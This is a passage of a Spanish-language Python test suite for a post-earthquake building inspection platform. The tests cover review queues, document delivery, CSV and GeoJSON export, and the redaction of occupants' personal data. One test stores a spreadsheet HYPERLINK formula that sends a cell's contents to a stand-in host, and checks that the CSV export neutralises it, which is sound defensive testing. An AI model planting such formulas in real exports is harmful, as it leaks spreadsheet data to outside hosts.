        vigente = {e["edificacion_id"]: e for e in plataforma.edificaciones(self.conn)}["EDI-H"]
        self.assertEqual((vigente["n_inspecciones"], vigente["inspeccion_id"], vigente["categoria"]), (2, "INS-H2", "A"))
        self.assertEqual([e["inspeccion_id"] for e in plataforma.edificaciones(self.conn, evento_id=EVENTO)], ["INS-H1"])
        self.assertEqual(plataforma.historial(self.conn, "NO-EXISTE"), [])

    def test_cola_de_revision_y_cierre(self):
        fa, fb, fd = self.tres_edificaciones()
        cola = plataforma.cola_revision(self.conn, ahora="2026-10-21T16:00:00-05:00")
        self.assertEqual([c["ficha_id"] for c in cola], [fd["ficha_id"], fb["ficha_id"]])  # alta antes que baja
        d = cola[0]
        # Vence 24 h después del cálculo (2026-10-21T10:00-05:00); a las 16:00 quedan 18 h.
        self.assertEqual((d["categoria"], d["prioridad"], d["vence_en"]), ("D", "alta", "2026-10-22T10:00:00-05:00"))
        self.assertEqual((d["horas_restantes"], d["vencida"], d["aviso_provisional"]), (18.0, False, True))
        self.assertEqual(cola[1]["alertas"], ["foto_relacion_muro_columna"])
        tarde = plataforma.cola_revision(self.conn, ahora="2026-10-22T12:00:00-05:00")
        self.assertEqual([(c["horas_restantes"], c["vencida"]) for c in tarde], [(-2.0, True), (-2.0, True)])

        # D: el revisor coincide; la ficha se emite sin aviso provisional (23 h: dentro del plazo).
        rd = plataforma.registrar_revision(self.conn, fd["ficha_id"], registro_revision("D", "D", "2026-10-22T09:00:00-05:00"),
                                           revisor=REVISOR)
        rev = self.conn.execute("SELECT * FROM revision_segundo_nivel WHERE id = ?", (rd,)).fetchone()
        self.assertEqual((rev["categoria_final"], rev["discrepancia"], rev["dentro_de_plazo"]), ("D", 0, 1))
        self.assertEqual([c["ficha_id"] for c in plataforma.cola_revision(self.conn, ahora="2026-10-22T09:00:00-05:00")],
                         [fb["ficha_id"]])
        # B: el revisor pide C; prevalece C, la prioridad de C sin uso esencial es media (25 h: fuera del plazo).
        plataforma.registrar_revision(self.conn, fb["ficha_id"], registro_revision("B", "C", "2026-10-22T11:00:00-05:00"))
        fichab = plataforma.obtener_ficha(self.conn, fb["ficha_id"])
        self.assertEqual((fichab["categoria_evaluador"], fichab["categoria"], fichab["estado"], fichab["prioridad"]),
                         ("B", "C", "emitida", "media"))
        self.assertFalse(fichab["aviso_provisional"])
        # El revisor subió la categoría: la causa pasa a ser su concepto.
        self.assertEqual(fichab["cambios"][-1]["campos"], {
            "categoria": ["B", "C"], "estado": ["en_revision", "emitida"], "aviso_provisional": [1, 0], "prioridad": ["baja", "media"],
            "causa": ["R", "revision_segundo_nivel"],
        })
        revb = self.conn.execute("SELECT discrepancia, dentro_de_plazo FROM revision_segundo_nivel WHERE ficha_id = ?",
                                 (fb["ficha_id"],)).fetchone()
        self.assertEqual(tuple(revb), (1, 0))
        self.assertEqual(plataforma.cola_revision(self.conn, ahora="2026-10-22T12:00:00-05:00"), [])
        self.assertEqual(plataforma.verificar_huellas(self.conn), [])

    def test_revision_rechaza_registros_incoherentes(self):
        _, fb, fd = self.tres_edificaciones()
        sin_matricula = Evaluador(id="REV-SIN", nombre="Revisor sin matrícula", rol="revisor", matricula=None)
        with self.assertRaisesRegex(ErrorPlataforma, "matrícula"):
            plataforma.registrar_revision(self.conn, fd["ficha_id"],
                                          registro_revision("D", "D", "2026-10-22T09:00:00-05:00", revisor_id="REV-SIN"),
                                          revisor=sin_matricula)
        # La transacción se deshizo: el revisor sin matrícula no quedó guardado.
        self.assertEqual(self.conn.execute("SELECT count(*) FROM evaluador WHERE id = 'REV-SIN'").fetchone()[0], 0)
        menos_restrictiva = dict(registro_revision("D", "B", "2026-10-22T09:00:00-05:00"), categoria_final="B")
        with self.assertRaisesRegex(ErrorPlataforma, "más restrictiva"):
            plataforma.registrar_revision(self.conn, fd["ficha_id"], menos_restrictiva, revisor=REVISOR)
        with self.assertRaisesRegex(ErrorPlataforma, "persona distinta"):
            plataforma.registrar_revision(self.conn, fd["ficha_id"],
                                          registro_revision("D", "D", "2026-10-22T09:00:00-05:00", revisor_id="EV-01"))
        with self.assertRaisesRegex(ErrorPlataforma, "no está registrado"):
            plataforma.registrar_revision(self.conn, fd["ficha_id"],
                                          registro_revision("D", "D", "2026-10-22T09:00:00-05:00", revisor_id="REV-XX"))
        with self.assertRaisesRegex(ErrorPlataforma, "anterior"):
            plataforma.registrar_revision(self.conn, fd["ficha_id"], registro_revision("D", "D", "2026-10-21T09:00:00-05:00"),
                                          revisor=REVISOR)
        with self.assertRaisesRegex(ErrorPlataforma, "propuso"):
            plataforma.registrar_revision(self.conn, fb["ficha_id"], registro_revision("A", "C", "2026-10-22T09:00:00-05:00"),
                                          revisor=REVISOR)
        self.assertEqual(self.contar("revision_segundo_nivel"), 0)
        plataforma.registrar_revision(self.conn, fd["ficha_id"], registro_revision("D", "D", "2026-10-22T09:00:00-05:00"),
                                      revisor=REVISOR)
        with self.assertRaisesRegex(ErrorPlataforma, "ya tiene revisión"):
            plataforma.registrar_revision(self.conn, fd["ficha_id"], registro_revision("D", "D", "2026-10-22T10:00:00-05:00"))
        self.assertEqual(self.contar("revision_segundo_nivel"), 1)

    def test_documentos_entrega_y_autoridad(self):
        fa, fb, _ = self.tres_edificaciones()
        tex = self.dir / "ficha_A.tex"
        tex.write_bytes(b"contenido de la ficha A")
        doc = plataforma.registrar_documento(self.conn, fa["ficha_id"], "ficha", tex)
        self.assertEqual(plataforma.registrar_documento(self.conn, fa["ficha_id"], "ficha", tex), doc)
        self.assertEqual(self.conn.execute("SELECT sha256 FROM documento WHERE id = ?", (doc,)).fetchone()[0],
                         hashlib.sha256(b"contenido de la ficha A").hexdigest())
        with self.assertRaises(ErrorPlataforma):
            plataforma.registrar_documento(self.conn, fa["ficha_id"], "certificado", tex)
        with self.assertRaises(ErrorPlataforma):
            plataforma.registrar_documento(self.conn, fa["ficha_id"], "ficha", tex, sha256="no-es-una-huella")
        with self.assertRaisesRegex(ErrorPlataforma, "no tiene informe"):
            plataforma.registrar_entrega_informe(self.conn, fa["ficha_id"], "2026-10-21", "impreso")
        plataforma.registrar_documento(self.conn, fa["ficha_id"], "informe", self.dir / "informe_A.pdf", "a" * 64)
        with self.assertRaises(ErrorPlataforma):
            plataforma.registrar_entrega_informe(self.conn, fa["ficha_id"], "2026-10-21", "whatsapp")
        plataforma.registrar_entrega_informe(self.conn, fa["ficha_id"], "2026-10-21", "qr")
        # Ficha en revisión: se entrega el aviso provisional, no el informe definitivo.
        plataforma.registrar_documento(self.conn, fb["ficha_id"], "aviso", self.dir / "aviso_B.pdf", "b" * 64)
        plataforma.registrar_documento(self.conn, fb["ficha_id"], "informe", self.dir / "informe_B.pdf", "c" * 64)
        with self.assertRaisesRegex(ErrorPlataforma, "aviso provisional"):
            plataforma.registrar_entrega_informe(self.conn, fb["ficha_id"], "2026-10-21", "impreso")
        # Decisión de la autoridad: a lo sumo una por ficha; seguimientos 1-N.
        did = plataforma.registrar_decision_autoridad(self.conn, fa["ficha_id"], "Acto de laboratorio 002", "2026-10-22")
        with self.assertRaisesRegex(ErrorPlataforma, "0..1"):
            plataforma.registrar_decision_autoridad(self.conn, fa["ficha_id"], "Otro acto", "2026-10-23")
        with self.assertRaisesRegex(sqlite3.IntegrityError, "UNIQUE"):
            self.copiar_fila("decision_autoridad", did)
        self.conn.rollback()
        plataforma.registrar_seguimiento(self.conn, did, "reparacion", "ejecutada", "2026-10-24", "Reparación de fisuras")
        plataforma.registrar_seguimiento(self.conn, did, "reparacion", "verificada", "2026-10-25")
        with self.assertRaises(ErrorPlataforma):
            plataforma.registrar_seguimiento(self.conn, did, "pintura", "pendiente", "2026-10-25")
        with self.assertRaises(ErrorPlataforma):
            plataforma.registrar_medicion(self.conn, "NO-EXISTE", "monitoreo", "2026-10-25")
        h = plataforma.historial(self.conn, "EDI-A")[0]
        self.assertEqual([s["estado"] for s in h["decision_autoridad"]["seguimientos"]], ["ejecutada", "verificada"])
        self.assertEqual(sorted(d["tipo"] for d in h["documentos"]), ["ficha", "informe"])
        self.assertTrue(h["informe_entregado"])
        self.assertEqual(h["informe_medio"], "qr")


# ---------------------------------------------------------------------------
# Exportación, resumen y datos personales
# ---------------------------------------------------------------------------


class PruebasExportacion(BasePlataforma):
    def test_exportar_csv_utf8_una_fila_por_registro(self):
        self.tres_edificaciones()
        ia2 = inspeccion_caso("INS-A2", "EDI-A2", CASO_A)
        ia2.elementos[0].observaciones = "Primera línea\nsegunda línea, con coma y \"comillas\""
        self.registrar(ia2, ficha(ia2, CASO_A))
        rutas = plataforma.exportar_csv(self.conn, self.dir / "csv")
        self.assertEqual([r.name for r in rutas], [f"{t}.csv" for t in plataforma.TABLAS])
        for ruta, tabla in zip(rutas, plataforma.TABLAS):
            with self.subTest(tabla=tabla):
                crudo = ruta.read_bytes()
                self.assertFalse(crudo.startswith(b"\xef\xbb\xbf"))
                texto = crudo.decode("utf-8")
                filas = list(csv.reader(texto.splitlines(keepends=True)))
                columnas = [r["name"] for r in self.conn.execute(f"PRAGMA table_info({tabla})")]
                self.assertEqual(filas[0], columnas + ["aviso_laboratorio"])
                self.assertEqual(len(filas) - 1, self.contar(tabla))
                self.assertTrue(all(f[-1] == AVISO_LABORATORIO for f in filas[1:]))
        edificaciones = (self.dir / "csv" / "edificacion.csv").read_text(encoding="utf-8")
        self.assertIn("Quibdó", edificaciones)
        self.assertIn("Chocó", edificaciones)
        with (self.dir / "csv" / "elemento_evaluado.csv").open(encoding="utf-8", newline="") as fh:
            obs = [f["observaciones"] for f in csv.DictReader(fh)]
        self.assertIn("Primera línea\nsegunda línea, con coma y \"comillas\"", obs)
        with (self.dir / "csv" / "ficha_decision.csv").open(encoding="utf-8", newline="") as fh:
            fichas = list(csv.DictReader(fh))
        self.assertEqual(len(fichas), 4)
        self.assertEqual({json.loads(f["alertas"])[0]["codigo"] for f in fichas if f["inspeccion_id"] == "INS-B"},
                         {"foto_relacion_muro_columna"})
        self.assertIn(AVISO_LABORATORIO, (self.dir / "csv" / "LEEME.txt").read_text(encoding="utf-8"))

    def test_exportar_geojson_rfc7946(self):
        self.tres_edificaciones()

        def sin_no_finitos(nombre):
            raise ValueError(f"valor no válido en JSON: {nombre}")

        ruta = plataforma.exportar_geojson(self.conn, self.dir / "edificaciones.geojson")
        datos = json.loads(ruta.read_text(encoding="utf-8"), parse_constant=sin_no_finitos)
        self.assertEqual(datos["type"], "FeatureCollection")
        self.assertNotIn("crs", datos)  # RFC 7946: WGS 84 implícito
        self.assertEqual(datos["aviso"], AVISO_LABORATORIO)
        entidades = {f["id"]: f for f in datos["features"]}
        self.assertEqual(set(entidades), {"EDI-A", "EDI-B", "EDI-D"})
        esperadas = {
            "EDI-A": ([-76.638144, 5.682166], "A", 0.95, "baja", "emitida"),
            "EDI-B": ([-78.764073, 1.807399], "B", 0.75, "baja", "en_revision"),
            "EDI-D": ([-76.638144, 5.682166], "D", 0.50, "alta", "en_revision"),
        }
        for clave, (coords, categoria, r, prioridad, estado) in esperadas.items():
            f = entidades[clave]
            with self.subTest(edificacion=clave):
                self.assertEqual(f["type"], "Feature")
                self.assertEqual(f["geometry"], {"type": "Point", "coordinates": coords})
                lon, lat = f["geometry"]["coordinates"]
                self.assertTrue(-180 <= lon <= 180 and -90 <= lat <= 90)
                self.assertLess(lon, -66.8)  # primero la longitud (oeste de Colombia)
                p = f["properties"]
                self.assertEqual((p["categoria"], p["r_min"], p["prioridad"], p["estado"]), (categoria, r, prioridad, estado))
                self.assertEqual((p["version_protocolo"], p["version_tablas"]), (VERSION_PROTOCOLO, "v0-lab"))
        self.assertEqual(datos["bbox"], [-78.764073, 1.807399, -76.638144, 5.682166])

    def test_resumen_por_categoria_y_municipio(self):
        fa, fb, fd = self.tres_edificaciones()
        r = plataforma.resumen(self.conn)
        self.assertEqual(r["por_categoria"], {"A": 1, "B": 1, "C": 0, "D": 1})
        self.assertEqual(r["por_prioridad"], {"baja": 2, "media": 0, "alta": 1})
        self.assertEqual(r["por_estado"], {"en_revision": 2, "emitida": 1})
        self.assertEqual(r["por_municipio"], {
            "27001": {"municipio": "Quibdó", "departamento": "Chocó", "total": 2, "A": 1, "B": 0, "C": 0, "D": 1},
            "52835": {"municipio": "San Andrés de Tumaco", "departamento": "Nariño", "total": 1, "A": 0, "B": 1, "C": 0, "D": 0},
        })
        self.assertEqual({k: v["total"] for k, v in r["por_departamento"].items()}, {"27": 2, "52": 1})
        self.assertEqual((r["total_edificaciones"], r["total_fichas"], r["pendientes_revision"]), (3, 3, 2))
        self.assertIsNone(r["indicadores"]["porcentaje_cd_con_revision"])
        plataforma.registrar_revision(self.conn, fd["ficha_id"], registro_revision("D", "D", "2026-10-22T09:00:00-05:00"),
                                      revisor=REVISOR)
        ind = plataforma.resumen(self.conn)["indicadores"]
        self.assertEqual((ind["fichas_cd_emitidas"], ind["fichas_cd_emitidas_con_revision"], ind["porcentaje_cd_con_revision"]),
                         (1, 1, 100.0))
        self.assertEqual((ind["fichas_emitidas"], ind["informes_entregados"], ind["porcentaje_informes_entregados"]),
                         (2, 0, 0.0))
        self.assertEqual(plataforma.resumen(self.conn, evento_id="OTRO")["total_edificaciones"], 0)

    def test_no_guarda_datos_personales_de_ocupantes(self):
        self.preparar()
        prohibidas = re.compile(r"ocupante|propietari|residente|habitante|arrendatari|inquilin|cedula|telefono|celular|"
                                r"correo|email|contacto|documento_identidad")
        for tabla in plataforma.TABLAS:
            for col in self.conn.execute(f"PRAGMA table_info({tabla})"):
                self.assertIsNone(prohibidas.search(col["name"]), f"{tabla}.{col['name']}")
        insp = inspeccion_caso(
            "INS-P", "EDI-P", CASO_B,
            observaciones="Propietaria: María Gómez; tel. 310 456 7890, correo maria.gomez@example.com, "
                          "CC 1.077.123.456. Fisura diagonal de 0,3 mm en C-3.",
        )
        insp.elementos[0].observaciones = "Contacto: Pedro Pérez, 300-123-4567"
        insp.ocupantes = [{"nombre": "Rosa Mena", "telefono": "3209876543"}]  # dato ajeno al modelo
        ids = self.registrar(insp, ficha(insp, CASO_B, alertas=[ADVERTENCIA],
                                         medida_inmediata="Llamar a Rosa Mena al 3209876543"))
        plataforma.registrar_documento(self.conn, ids["ficha_id"], "aviso", self.dir / "aviso.pdf", "d" * 64)
        plataforma.exportar_csv(self.conn, self.dir / "csv")
        plataforma.exportar_geojson(self.conn, self.dir / "mapa.geojson")
        volcado = "\n".join(self.conn.iterdump())
        volcado += "".join(p.read_text(encoding="utf-8") for p in (self.dir / "csv").glob("*.csv"))
        volcado += (self.dir / "mapa.geojson").read_text(encoding="utf-8")
        for dato in ("María Gómez", "310 456 7890", "maria.gomez@example.com", "1.077.123.456", "Pedro Pérez",
                     "300-123-4567", "3209876543"):
            self.assertNotIn(dato, volcado)
        self.assertIn("Fisura diagonal de 0,3 mm en C-3.", volcado)
        self.assertIn(plataforma.MARCA_DATO_PERSONAL, volcado)

    def test_depurar_texto(self):
        m = plataforma.MARCA_DATO_PERSONAL
        self.assertEqual(plataforma.depurar_texto("Llamar al 310 456 7890."), f"Llamar al {m}.")
        self.assertEqual(plataforma.depurar_texto("Fijo +57 604 444 5566"), f"Fijo {m}")
        self.assertEqual(plataforma.depurar_texto("escribir a ana@ejemplo.org"), f"escribir a {m}")
        self.assertEqual(plataforma.depurar_texto("cédula No. 1077123456"), m)
        self.assertEqual(plataforma.depurar_texto("Propietario: Juan Pérez; grieta en muro"),
                         f"Propietario: {m}; grieta en muro")
        tecnico = "Ocupantes: 30 estudiantes; foto IMG_20261021_101530.jpg; R = 0.875; fisura de 0,3 mm en C-3"
        self.assertEqual(plataforma.depurar_texto(tecnico), tecnico)
        self.assertEqual(plataforma.depurar_texto(None), "")



class PruebasCorrecciones(BasePlataforma):
    """Cambios del esquema 2: causa y firma tras la revisión, resolución de alertas, fuente de la actividad y exportación."""

    def test_registrar_evaluador(self):
        ev = Evaluador(id="EV-NUEVO", nombre="Evaluadora nueva", rol="ingeniero", matricula="LAB-0777", entidad="Entidad A")
        self.assertEqual(plataforma.registrar_evaluador(self.conn, ev, formacion="Nivel 2 (ingeniera que firma)"), "EV-NUEVO")
        fila = self.conn.execute("SELECT * FROM evaluador WHERE id = 'EV-NUEVO'").fetchone()
        self.assertEqual((fila["rol"], fila["matricula"], fila["formacion"], fila["entidad"]),
                         ("ingeniero", "LAB-0777", "Nivel 2 (ingeniera que firma)", "Entidad A"))
        # Actualizar sin formación conserva la que tenía y anota el cambio.
        plataforma.registrar_evaluador(self.conn, Evaluador("EV-NUEVO", "Evaluadora nueva", "ingeniero", "LAB-0777", "Entidad B"))
        fila = self.conn.execute("SELECT * FROM evaluador WHERE id = 'EV-NUEVO'").fetchone()
        self.assertEqual((fila["formacion"], fila["entidad"]), ("Nivel 2 (ingeniera que firma)", "Entidad B"))
        self.assertEqual(json.loads(fila["cambios"])[-1]["campos"], {"entidad": ["Entidad A", "Entidad B"]})
        with self.assertRaisesRegex(ErrorPlataforma, "rol"):
            plataforma.registrar_evaluador(self.conn, Evaluador("EV-MAL", "Sin rol válido", "tecnico", None))
        self.assertEqual(plataforma.verificar_huellas(self.conn), [])

    def test_revision_con_firma_del_revisor_y_resolucion_de_alertas(self):
        self.preparar()
        sin_matricula = Evaluador(id="EV-SM", nombre="Evaluador sin matrícula", rol="evaluador", matricula=None)
        insp = inspeccion_caso("INS-SM", "EDI-SM", CASO_A, evaluador=sin_matricula)
        bloqueante = Alerta("ingeniero_sin_matricula", "bloqueante", "La ficha debe firmarla un ingeniero con matrícula")
        ids = self.registrar(insp, ficha(insp, CASO_A, alertas=[bloqueante, INFORMATIVA]))
        ingeniera = Evaluador("REV-ING", "Ingeniera revisora", "ingeniero", "LAB-0103", "Laboratorio")
        incompleto = registro_revision("A", "A", "2026-10-21T12:00:00-05:00", revisor_id="REV-ING", firma_revisor=True,
                                       alertas=[{"codigo": "ingeniero_sin_matricula", "severidad": "bloqueante", "resolucion": "Firma la revisora"}])
        with self.assertRaisesRegex(ErrorPlataforma, "resolver o justificar cada alerta"):
            plataforma.registrar_revision(self.conn, ids["ficha_id"], incompleto, revisor=ingeniera)
        completo = dict(incompleto, alertas=incompleto["alertas"] + [
            {"codigo": "q_por_defecto", "severidad": "informativa", "resolucion": "Informativa: queda registrada"}])
        rev_id = plataforma.registrar_revision(self.conn, ids["ficha_id"], completo, revisor=ingeniera)
        f = plataforma.obtener_ficha(self.conn, ids["ficha_id"])
        self.assertEqual((f["firma_nombre"], f["firma_rol"], f["firma_matricula"], f["estado"], f["causa"]),
                         ("Ingeniera revisora", "ingeniero", "LAB-0103", "emitida", "R"))
        rev = self.conn.execute("SELECT * FROM revision_segundo_nivel WHERE id = ?", (rev_id,)).fetchone()
        self.assertEqual(rev["firma_revisor"], 1)
        self.assertEqual([a["codigo"] for a in json.loads(rev["alertas"])], ["ingeniero_sin_matricula", "q_por_defecto"])
        self.assertEqual(plataforma.verificar_huellas(self.conn), [])

    def test_revision_que_sube_la_categoria_guarda_la_ficha_revisada(self):
        self.preparar()
        insp = inspeccion_caso("INS-NE", "EDI-NE", CASO_A)
        res = ficha(insp, CASO_A, categoria="B", causa="no_estructural", categoria_no_estructural="B",
                    medida_inmediata="Retirar el antepecho; llamar a Rosa Mena 3209876543", alertas=[ADVERTENCIA])
        ids = self.registrar(insp, res)
        revisada = copy.deepcopy(res)
        revisada.categoria, revisada.causa, revisada.medida_inmediata, revisada.estado = "C", "revision_segundo_nivel", "", "emitida"
        revisada.prioridad, revisada.aviso_provisional = "media", False
        plataforma.registrar_revision(self.conn, ids["ficha_id"], registro_revision("B", "C", "2026-10-21T12:00:00-05:00"),
                                      revisor=REVISOR, resultado=revisada)
        f = plataforma.obtener_ficha(self.conn, ids["ficha_id"])
        self.assertEqual((f["categoria"], f["causa"], f["medida_inmediata"], f["categoria_evaluador"]),
                         ("C", "revision_segundo_nivel", "", "B"))
        self.assertEqual(f["resultado"]["categoria"], "B")  # la columna resultado conserva el cálculo del motor
        guardada = json.loads(self.conn.execute("SELECT resultado FROM revision_segundo_nivel").fetchone()[0])
        self.assertEqual((guardada["categoria"], guardada["causa"]), ("C", "revision_segundo_nivel"))
        self.assertNotIn("3209876543", json.dumps(guardada, ensure_ascii=False))
        mala = copy.deepcopy(revisada)
        mala.categoria = "D"
        insp2 = inspeccion_caso("INS-NE2", "EDI-NE2", CASO_A)
        ids2 = self.registrar(insp2, ficha(insp2, CASO_A, categoria="B", alertas=[ADVERTENCIA]))
        mala.inspeccion_id = "INS-NE2"
        with self.assertRaisesRegex(ErrorPlataforma, "no corresponde"):
            plataforma.registrar_revision(self.conn, ids2["ficha_id"], registro_revision("B", "C", "2026-10-21T12:00:00-05:00"),
                                          revisor=REVISOR, resultado=mala)

    def test_nivel_calculado_y_nivel_del_equipo_el_mismo_dia(self):
        self.preparar()
        rj = plataforma.registrar_actividad_replicas(self.conn, EVENTO, "narino_costa", "bajo", {"p": 0.03}, "2026-10-21",
                                                     "2026-11-20", fuente="rj")
        equipo = plataforma.registrar_actividad_replicas(self.conn, EVENTO, "narino_costa", "alto", {}, "2026-10-21", None,
                                                         fuente="equipo")
        self.assertNotEqual(rj, equipo)
        self.assertEqual(plataforma.registrar_actividad_replicas(self.conn, EVENTO, "narino_costa", "alto", {}, "2026-10-21",
                                                                 None, fuente="equipo"), equipo)
        with self.assertRaises(ErrorPlataforma):
            plataforma.registrar_actividad_replicas(self.conn, EVENTO, "narino_costa", "alto", {}, "2026-10-21", None,
                                                    fuente="inventada")

    def test_tablas_reconstruidas_desde_la_version_registrada(self):
        self.preparar()
        t = plataforma.tablas_registradas(self.conn, self.version_id)
        self.assertEqual((t.version, t.eta, t.peso_q, t.tabla_propia, t.matriz_decision, t.parametros),
                         (TABLAS.version, TABLAS.eta, TABLAS.peso_q, TABLAS.tabla_propia, TABLAS.matriz_decision, TABLAS.parametros))
        # Un cambio por fuera de la plataforma no pasa la huella.
        self.conn.execute("UPDATE version_calibracion SET factores = replace(factores, '0.95', '0.97') WHERE id = ?", (self.version_id,))
        with self.assertRaisesRegex(ErrorPlataforma, "huella"):
            plataforma.tablas_registradas(self.conn, self.version_id)
        with self.assertRaisesRegex(ErrorPlataforma, "No existe"):
            plataforma.tablas_registradas(self.conn, 999)

    def test_csv_sin_formulas(self):
        self.preparar()
        insp = inspeccion_caso("INS-F", "EDI-F", CASO_A, nombre='=HYPERLINK("http://ejemplo.invalid/?d="&A1,"Ver plano")')
        insp.elementos[0].observaciones = "-grieta diagonal"
        self.registrar(insp, ficha(insp, CASO_A))
        plataforma.exportar_csv(self.conn, self.dir / "csv")
        with (self.dir / "csv" / "edificacion.csv").open(encoding="utf-8", newline="") as fh:
            (fila,) = list(csv.DictReader(fh))
        self.assertEqual(fila["nombre"], "'=HYPERLINK(\"http://ejemplo.invalid/?d=\"&A1,\"Ver plano\")")
        self.assertEqual(fila["lon"], "-76.638144")  # los números no llevan apóstrofo
        with (self.dir / "csv" / "elemento_evaluado.csv").open(encoding="utf-8", newline="") as fh:
            self.assertIn("'-grieta diagonal", [f["observaciones"] for f in csv.DictReader(fh)])
        self.assertIn("apóstrofo", (self.dir / "csv" / "LEEME.txt").read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
